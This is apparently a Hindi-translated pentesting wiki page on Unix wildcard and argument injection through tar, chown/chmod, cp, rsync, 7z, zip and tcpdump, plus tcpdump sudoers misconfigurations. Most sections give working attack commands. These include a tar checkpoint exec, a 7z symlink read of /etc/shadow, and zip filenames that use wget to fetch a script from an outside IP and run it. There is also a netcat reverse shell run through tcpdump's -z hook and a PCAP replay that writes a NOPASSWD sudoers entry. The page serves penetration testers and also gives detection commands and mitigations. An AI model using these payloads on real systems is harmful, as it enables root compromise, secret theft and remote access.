# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>वाइल्डकार्ड की मदद से तरकीबें

{{#include ../../banners/hacktricks-training.md}}

> वाइल्डकार्ड (जिसे *glob* भी कहते हैं) में **आर्ग्युमेंट इंजेक्शन** तब होता है, जब कोई विशेषाधिकार-प्राप्त स्क्रिप्ट किसी Unix बाइनरी, जैसे `tar`, `chown`, `rsync`, `zip`, `7z`, … को `*` जैसे बिना उद्धरण वाले वाइल्डकार्ड के साथ चलाती है।  
> चूँकि शेल बाइनरी को चलाने से **पहले** वाइल्डकार्ड का विस्तार करता है, इसलिए कार्यशील निर्देशिका में फ़ाइलें बनाने में सक्षम हमलावर ऐसे फ़ाइलनाम बना सकता है जो `-` से शुरू हों, ताकि उन्हें **डेटा के बजाय विकल्प** के रूप में समझा जाए, और इस तरह मनमाने फ़्लैग या यहाँ तक कि कमांड भी चुपके से भेजे जा सकते हैं।<sup>[[6]](#references)</sup>
> यह पृष्ठ 2026 तक के उपयोगी प्रिमिटिव और हालिया शोध को संकलित करता है।

विशेषाधिकार-प्राप्त जॉब खोजने के लिए, [cron और systemd टाइमर](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md) देखें। rsync से जुड़े डेमन-विशिष्ट जोखिमों के लिए, [rsync का पेनिट्रेशन परीक्षण](../../network-services-pentesting/873-pentesting-rsync.md) देखें।

## <span class="translation-source-anchor" id="chown--chmod"></span>फ़ाइल स्वामी बदलना / अनुमतियाँ बदलना

वाइल्डकार्ड से विस्तार होने पर विकल्प जैसे दिखने वाले फ़ाइलनाम का दुरुपयोग करके `--reference` फ़्लैग के माध्यम से **किसी संदर्भ फ़ाइल से स्वामी/समूह या अनुमति बिट कॉपी किए जा सकते हैं**।<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

जब रूट बाद में कुछ इस तरह चलाता है:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

विस्तारित `--reference=.drf.php` स्पष्ट स्वामी/मोड को अधिलेखित कर देता है, जिससे मेल खाने वाली फ़ाइलों को `.drf.php` से मेटाडेटा विरासत में मिलता है (और ऊपर दिए गए सेटअप में, वे हमलावर के लिए लिखने योग्य हो जाती हैं)।<sup>[[6]](#references)</sup>

पूरे विशेषाधिकार-प्राप्त हेल्पर की समीक्षा करें, सिर्फ़ उसकी `chown` वाली पंक्ति की नहीं। स्वामित्व बदलने पर set-user-ID या set-group-ID बिट हट सकते हैं; [POSIX विशेषाधिकार-प्राप्त स्थिति को इम्प्लीमेंटेशन पर निर्भर छोड़ता है](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html)। उसी जॉब में बाद का `chmod` पहले चुनी गई फ़ाइलों पर उन बिट को फिर से सेट कर सकता है, जिससे नतीजा बदल जाता है। इसे निष्पादन योग्य विशेषाधिकार-प्राप्ति पथ मानने से पहले वास्तविक कमांड क्रम, लिखने योग्य ग्लॉब डायरेक्टरी, प्रभावित फ़ाइल और लिंक का व्यवहार, परिणामी स्वामी और मोड, तथा माउंट में set-user-ID लागू होता है या नहीं—इन सबकी पुष्टि करें। हेल्पर को पढ़ा न जा सके, तो ये चरण अज्ञात रहते हैं।

*PoC और टूल*: [`wildpwn`](https://github.com/localh0t/wildpwn) (संयुक्त हमला)।<sup>[[7]](#references)</sup>
विवरण के लिए क्लासिक DefenseCode पेपर भी देखें।<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>विशेषाधिकार-प्राप्त स्क्रिप्ट में GNU `cp`

ऐसी रूट द्वारा चलाई जाने वाली स्क्रिप्ट की समीक्षा करें जो कॉल करने वाले द्वारा चुनी गई कार्यशील डायरेक्टरी से बिना किसी उपसर्ग वाले ग्लॉब के साथ कॉपी करती हो, जैसे `cp .version * /etc/app/staged/`, जबकि कम विशेषाधिकार वाला उपयोगकर्ता वहाँ फ़ाइलनाम बना सकता हो। GNU `cp`, `*` से विस्तारित होकर आने वाले डैश से शुरू फ़ाइलनाम को विकल्प के रूप में पार्स कर सकता है। इसका `--preserve=mode` विकल्प नई कॉपी में स्रोत के मोड बिट बनाए रख सकता है, और `--target-directory` कॉपी का गंतव्य बदल सकता है। इनमें से किसी भी प्रभाव की पुष्टि के लिए स्क्रिप्ट की सटीक शाखा, गंतव्य की स्थिति, प्रभावी विशेषाधिकार, फ़ाइलसिस्टम नीति और GNU `cp` का व्यवहार जाँचना ज़रूरी है; केवल sudo नियम या स्क्रिप्ट का पाठ विशेषाधिकार-वृद्धि सिद्ध नहीं करता। ऑपरेंड के आगे `./` लगाने या `--` से विकल्प पार्सिंग समाप्त करने पर GNU `cp` में डैश से शुरू नाम की यह व्याख्या रुक जाती है ([GNU Coreutils FAQ](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [`cp` मैनुअल](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html))।

---

## tar

### GNU tar

GNU tar की **चेकपॉइंट** सुविधा और चेकपॉइंट क्रियाओं का दुरुपयोग करके मनमाने कमांड निष्पादित करें।<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

जब रूट, उदाहरण के लिए, `tar -czf /root/backup.tgz *` चलाता है, तो `shell.sh` रूट के रूप में निष्पादित होती है।<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>bsdtar / macOS कंप्रेसर ओवरराइड की सीमा

हाल के macOS में डिफ़ॉल्ट `tar` (`libarchive` पर आधारित) GNU tar का `--checkpoint` इंटरफ़ेस *उपलब्ध नहीं* कराता, लेकिन bsdtar बाहरी कंप्रेसर चुनने के लिए **--use-compress-program** का दस्तावेज़ देता है।<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
जब कोई विशेषाधिकार-प्राप्त स्क्रिप्ट `tar -cf backup.tar *` चलाती है, तो यह पीड़ित के `PATH` के ज़रिए `sh` चुनती है और bsdtar उसे कंप्रेसर के रूप में शुरू करता है।<sup>[[11]](#references)</sup> इससे विकल्प इंजेक्शन सिद्ध होता है, लेकिन अपने-आप में यह मनमाने कमांड चलाने का विश्वसनीय साधन नहीं है: वाइल्डकार्ड से बनी फ़ाइल के नाम में `/` नहीं हो सकता, और bsdtar संग्रह का डेटा देता है, न कि हमलावर द्वारा चुना गया शेल कमांड। कोड निष्पादन के लिए `PATH` के ज़रिए खोजे जाने वाले ऐसे निष्पादनयोग्य प्रोग्राम की भी ज़रूरत है जिसे नियंत्रित किया जा सके, या किसी अन्य आर्ग्युमेंट चैनल की जो उपयोगी प्रोग्राम का नाम दे सके।

---

## rsync

`rsync` आपको `-e` और `--rsync-path` जैसे कमांड-लाइन फ़्लैग के ज़रिए रिमोट शेल या रिमोट बाइनरी को ओवरराइड करने देता है।<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

अगर रूट बाद में डायरेक्टरी को `rsync -az * backup:/srv/` से संग्रहित करता है, तो इंजेक्ट किया गया फ़्लैग रिमोट-शेल तंत्र के ज़रिए शेल चला सकता है।<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (`rsync` मोड)।

---

## 7-Zip / 7z / 7za

भले ही विशेषाधिकार-प्राप्त स्क्रिप्ट वाइल्डकार्ड के आगे `--` लगाकर *रक्षात्मक* तरीका अपनाए (ताकि विकल्पों की पार्सिंग रुक जाए), 7-Zip CLI फ़ाइल नाम के आगे `@` लगाकर **फ़ाइल सूची वाली फ़ाइलें** स्वीकार करता है। इसे सिमलिंक के साथ जोड़ने पर आप *मनमानी फ़ाइलों का डेटा बाहर भेज सकते हैं*।<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

यदि रूट कुछ ऐसा चलाता है:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip `root.txt` (`/etc/shadow`) को फ़ाइल सूची के रूप में पढ़ने की कोशिश करेगा और फिर रुक जाएगा, साथ ही **सामग्री को stderr पर प्रिंट करेगा**।<sup>[[13]](#references)</sup>

यह `-- *` के बावजूद काम करता है, क्योंकि 7-Zip CLI सामान्य फ़ाइल नामों और `@listfiles`—दोनों को पोज़िशनल इनपुट के रूप में स्पष्ट रूप से स्वीकार करता है। इसलिए `@root.txt` जैसा अक्षरशः फ़ाइल नाम अब भी विशेष रूप से माना जाता है।<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Info-ZIP में आर्काइव-नाम इंजेक्शन `zip -T`

एक अलग इनपुट-सिंक तब मौजूद होता है, जब विशेषाधिकार-प्राप्त रैपर **हमलावर द्वारा नामित आर्काइव की जाँच** `zip -T` से करता है—भले ही रैपर उस नाम को एक उद्धृत आर्ग्युमेंट के रूप में देता हो और `*` का विस्तार कभी न करता हो। प्रभावित Unix Info-ZIP बिल्ड, परीक्षक को चलाने के लिए इस्तेमाल किए गए कमांड में आर्काइव पाथनाम को इंटरपोलेट करते हैं। इसके बाद आर्काइव के **फ़ाइलनाम** में मौजूद शेल मेटाकैरेक्टर—न कि आर्काइव की कोई प्रविष्टि और न ही इंजेक्ट किया गया `-TT` विकल्प—रैपर की पहचान के अंतर्गत कोड चला सकते हैं।<sup>[[19]](#references)[[20]](#references)</sup>

इंस्टॉल किए गए पैकेज की पैच स्थिति जाँचें: Debian ने `zip` 3.0-16 में इसे ठीक किया था, और विक्रेता के बैकपोर्ट में कोई दूसरा संस्करण हो सकता है। मूल रिपोर्ट के अनुसार macOS `zip` बिल्ड प्रभावित नहीं था।<sup>[[19]](#references)[[21]](#references)</sup>

प्रभावित बिल्ड पर, डिस्पोज़ेबल टेस्ट डायरेक्टरी में यह अहानिकर जाँच एक ऐसा आर्काइव बनाती है जिसके शाब्दिक फ़ाइलनाम में शेल सिंटैक्स होता है, और फिर `zip -T` से उसकी जाँच करने को कहती है। मार्कर फ़ाइल यह दिखाती है कि परीक्षक कमांड को शेल ने इंटरप्रेट किया था; इसके लिए आर्काइव की सामग्री पर नियंत्रण **आवश्यक नहीं** है—बस एक वैध आर्काइव बनाने से अधिक कुछ नहीं।<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>विकल्प जैसे दिखने वाले सदस्य फ़ाइलनाम

जब कोई एप्लिकेशन उपयोगकर्ता-नियंत्रित फ़ाइलनामों को `zip` को देता है (या तो वाइल्डकार्ड के ज़रिए या `--` के बिना नामों की गणना करके), तब दो अन्य व्यावहारिक प्रिमिटिव मौजूद होते हैं। इनके लिए आर्काइव पथनाम के बजाय *members* के रूप में दिए गए आर्ग्युमेंट पर नियंत्रण आवश्यक है।<sup>[[2]](#references)[[3]](#references)</sup>

- टेस्ट हुक के ज़रिए RCE: `-T` “आर्काइव टेस्ट” सक्षम करता है और `-TT <cmd>` परीक्षक की जगह कोई भी प्रोग्राम चलाता है (लंबा विकल्प: `--unzip-command <cmd>`)। अगर आप ऐसे फ़ाइल नाम इंजेक्ट कर सकते हैं जो `-` से शुरू होते हों, तो फ़्लैग को अलग-अलग फ़ाइल नामों में बाँटें, ताकि शॉर्ट-ऑप्शन पार्सिंग काम करे।<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

टिप्पणियाँ
- `'-T -TT <cmd>'` जैसा एक अकेला फ़ाइल नाम आज़माएँ ही नहीं—शॉर्ट विकल्पों को हर अक्षर के हिसाब से पार्स किया जाता है और यह विफल होगा। दिखाए गए अनुसार अलग-अलग टोकन इस्तेमाल करें।<sup>[[3]](#references)</sup>
- अगर एप्लिकेशन फ़ाइल नामों से स्लैश हटा देता है, तो किसी साधारण होस्ट/IP से फ़ेच करें (डिफ़ॉल्ट पथ `/index.html`), `-O` से स्थानीय रूप से सेव करें, फिर उसे चलाएँ।<sup>[[3]](#references)</sup>
- यह समझने के लिए कि आपके टोकन कैसे इस्तेमाल हो रहे हैं, `-sc` (प्रोसेस किए गए argv दिखाएँ) या `-h2` (अधिक सहायता) से पार्सिंग की जाँच करें।<sup>[[3]](#references)</sup>

उदाहरण (zip 3.0 में स्थानीय व्यवहार)।<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- डेटा बाहर भेजना/लीक: यदि वेब लेयर `zip` के stdout/stderr को प्रतिध्वनित करती है (जो साधारण wrappers में आम है), तो `--help` जैसे इंजेक्ट किए गए फ़्लैग या गलत विकल्पों से हुई विफलताएँ HTTP प्रतिक्रिया में दिखाई देंगी। इससे कमांड-लाइन इंजेक्शन की पुष्टि होती है और पेलोड को बेहतर बनाने में मदद मिलती है।<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>अतिरिक्त विकल्प-इंजेक्शन उम्मीदवार

जब कोई विशेषाधिकार-प्राप्त रैपर वाइल्डकार्ड के साथ लिखने योग्य डायरेक्टरी का विस्तार करता है, तो दस्तावेज़ीकृत इन विकल्प हुक की जाँच करना उपयोगी है।<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| बाइनरी | दुरुपयोग के लिए फ़्लैग | प्रभाव |
| --- | --- | --- |
| `flock` | `-c <cmd>` | शेल को कमांड स्ट्रिंग पास करें |
| `git`   | `-c core.sshCommand=<cmd>` | Git फ़ेच/पुश के लिए SSH के बजाय `<cmd>` का उपयोग करें |
| `scp`   | `-S <program>` | वैकल्पिक SSH-संगत कनेक्शन प्रोग्राम का उपयोग करें |

ये प्रिमिटिव *tar/rsync/zip* जैसे पुराने विकल्पों से आगे की जाँच के लिए उपयोगी हैं।

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>कमज़ोर रैपर और जॉब ढूँढ़ना

हाल के केस स्टडी और पहचान संबंधी मार्गदर्शन से पता चलता है कि वाइल्डकार्ड/argv इंजेक्शन अब केवल **cron + tar** की समस्या नहीं है।<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> यही बग श्रेणी बार-बार यहाँ दिखाई देती है:

- वेब सुविधाएँ जो हमलावर-नियंत्रित अपलोड डायरेक्टरी से “सब कुछ zip/tar के रूप में डाउनलोड” करती हैं
- वेंडर/एप्लायंस की डिबग शेल, जो हमलावर-नियंत्रित फ़ाइलनाम/फ़िल्टर फ़ील्ड वाला **tcpdump** रैपर उपलब्ध कराती हैं
- बैकअप या रोटेशन जॉब, जो लिखने योग्य डायरेक्टरी पर `tar`, `rsync`, `7z`, `zip`, `chown` या `chmod` चलाती हैं

उपयोगी शुरुआती जाँच के कमांड (`pspy` आह्वान में उसके दस्तावेज़ीकृत प्रोसेस/फ़ाइल-इवेंट और अंतराल फ़्लैग इस्तेमाल होते हैं)।<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

त्वरित अनुमान:

- कई GNU टूल के लिए `-- *` एक अच्छा समाधान है, लेकिन `7z`/`7za` के लिए **नहीं** , क्योंकि `@listfiles` को अलग से पार्स किया जाता है।<sup>[[13]](#references)</sup>
- `zip` के लिए ऐसे रैपर देखें जो उपयोगकर्ता-नियंत्रित फ़ाइलनामों की सीधे सूची बनाते हैं; छोटा-विकल्प विभाजन (`-T` + `-TT <cmd>`) शेल ग्लोब के बिना भी काम करता है।<sup>[[2]](#references)[[3]](#references)</sup>
- `tcpdump` के लिए उन रैपरों पर विशेष ध्यान दें जिनमें आप **आउटपुट फ़ाइल नाम**, **रोटेशन सेटिंग** या **कैप्चर-फ़ाइल रीप्ले** आर्ग्युमेंट नियंत्रित कर सकते हैं।<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>tcpdump रोटेशन हुक (-G/-W/-z): रैपर में argv इंजेक्शन के ज़रिए RCE

जब कोई प्रतिबंधित शेल या वेंडर रैपर, उपयोगकर्ता-नियंत्रित फ़ील्ड (जैसे “फ़ाइल नाम” पैरामीटर) जोड़कर `tcpdump` कमांड लाइन बनाता है और सख़्त कोटिंग/मान्यकरण नहीं करता, तो आप अतिरिक्त `tcpdump` फ़्लैग छिपाकर भेज सकते हैं। `-G` (समय-आधारित रोटेशन), `-W` (फ़ाइलों की संख्या सीमित करना) और `-z <cmd>` (रोटेशन के बाद चलने वाला कमांड) का संयोजन, tcpdump चलाने वाले उपयोगकर्ता के रूप में मनमाने कमांड निष्पादित करने देता है (एप्लायंस पर अक्सर root)।<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- आप `argv` को पास किए गए `tcpdump` को प्रभावित कर सकते हैं (उदाहरण के लिए, `/debug/tcpdump --filter=... --file-name=<HERE>` जैसे रैपर के ज़रिए)।<sup>[[4]](#references)[[18]](#references)</sup>
- रैपर फ़ाइल नाम फ़ील्ड में रिक्त स्थान या `-` से शुरू होने वाले टोकन को साफ़ नहीं करता।<sup>[[4]](#references)</sup>

क्लासिक PoC (लिखने योग्य पथ से रिवर्स शेल स्क्रिप्ट चलाता है)।<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` हर सेकंड रोटेट करता है, और `-W 1` एक रोटेट की गई फ़ाइल के बाद रुक जाता है; रोटेशन से पहले कैप्चर को एक मेल खाता पैकेट मिलना चाहिए।<sup>[[18]](#references)</sup>
- `-z <cmd>` हर रोटेशन पर पोस्ट-रोटेट कमांड एक बार चलाता है और बंद की गई savefile का पथ आर्ग्युमेंट के रूप में देता है; सुनिश्चित करें कि स्क्रिप्ट/इंटरप्रेटर के आर्ग्युमेंट का प्रबंधन आपके पेलोड से मेल खाता हो।<sup>[[18]](#references)</sup>

हटाने योग्य मीडिया के बिना वाले विकल्प:

- यदि आपके पास फ़ाइलें लिखने का कोई अन्य प्रिमिटिव है (जैसे, एक अलग कमांड रैपर जो आउटपुट रीडायरेक्शन की अनुमति देता है), तो अपनी स्क्रिप्ट किसी ज्ञात पथ पर रखें और `-z /path/script.sh` ट्रिगर करें; ज़रूरत पड़ने पर स्क्रिप्ट से ही `/bin/sh` चलवाएँ।<sup>[[18]](#references)</sup>
- यदि कोई विक्रेता रैपर आपको रोटेट किए गए पथ को चुनने देता है, तो उस पथ-नियंत्रण का ऑडिट केवल ऐसे पोस्ट-रोटेट कमांड के साथ करें जो अपने savefile आर्ग्युमेंट को इंटरप्रेट करता हो; सिर्फ़ पथ-नियंत्रण से फ़ाइल की सामग्री नहीं चलती।<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: वाइल्डकार्ड/अतिरिक्त आर्ग्युमेंट के साथ tcpdump → मनमाना लेखन/पठन और रूट

sudoers का एंटी-पैटर्न उदाहरण:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

यह नियम tcpdump के दस्तावेज़ित पार्सर के तहत कई विकल्पों की अनुमति देता है:<sup>[[3]](#references)[[18]](#references)</sup>
- `*` ग्लोब और उदार पैटर्न केवल पहले `-w` आर्ग्युमेंट को सीमित करते हैं। `tcpdump` कई `-w` विकल्प स्वीकार करता है; आख़िरी विकल्प लागू होता है।<sup>[[3]](#references)[[18]](#references)</sup>
- यह नियम अन्य विकल्पों को सीमित नहीं करता, इसलिए `-Z`, `-r`, `-V` आदि की अनुमति है।<sup>[[3]](#references)[[18]](#references)</sup>

प्रासंगिक प्रिमिटिव नीचे दिए गए हैं।<sup>[[3]](#references)[[18]](#references)</sup>
- दूसरे `-w` से गंतव्य पथ ओवरराइड करें (पहला केवल sudoers की शर्त पूरी करता है)।<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- सीमित ट्री से बाहर निकलने के लिए पहले `-w` के भीतर पथ ट्रैवर्सल करें।<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- `-Z root` से आउटपुट का स्वामित्व तय करें (कहीं भी रूट-स्वामित्व वाली फ़ाइलें बनाता है)।<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- `-r` के माध्यम से तैयार कैप्चर को रीप्ले करके PCAP-संरचित लेखन करें। `-w` आउटपुट में बाइनरी PCAP हेडर शामिल होते हैं, इसलिए यह **सामान्य** सटीक-बाइट मनमाना लेखन नहीं है। sudoers जैसा टेक्स्ट उपभोक्ता हेडर को अमान्य सिंटैक्स मानकर अस्वीकार करने के बावजूद बाद की पेलोड लाइन स्वीकार कर सकता है; इस लेखन पर निर्भर होने से पहले उपभोक्ता के व्यवहार की पुष्टि करें।<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>एम्बेड की गई sudoers लाइन वाला PCAP रीप्ले करें</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- `-V <file>` के साथ मनमानी फ़ाइल पढ़ें/गुप्त जानकारी लीक करें (savefiles की सूची को इंटरप्रेट करता है)। त्रुटि निदान में अक्सर लाइनें दोहराई जाती हैं, जिससे सामग्री लीक होती है।<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: Zip आर्ग्यूमेंट इंजेक्शन से RCE + tcpdump sudo मिसकॉन्फ़िगरेशन से प्रिविलेज एस्केलेशन](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - पूर्ण एक्सप्लॉइट चेन](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - वाइल्डकार्ड इंजेक्शन के ज़रिए संभावित शेल का पता चला](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [भविष्य की ओर वापसी: बेकाबू हुए Unix वाइल्डकार्ड (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [GNU Coreutils `chown` कमांड का उपयोग](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [GNU Coreutils `chmod` कमांड का उपयोग](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [GNU tar चेकपॉइंट](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [bsdtar(1) मैनुअल](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [rsync(1) मैनुअल](https://download.samba.org/pub/rsync/rsync.1)
- [13] [7-Zip कमांड लाइन सिंटैक्स](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [flock(1) मैनुअल](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [OpenBSD `scp` मैनुअल](https://man.openbsd.org/scp)
- [18] [tcpdump(8) मैनुअल](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Info-ZIP टेस्ट विकल्प कमांड इंजेक्शन](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Info-ZIP टेस्ट विकल्प कमांड इंजेक्शन का खुलासा](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - Info-ZIP कमांड इंजेक्शन सुधार](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
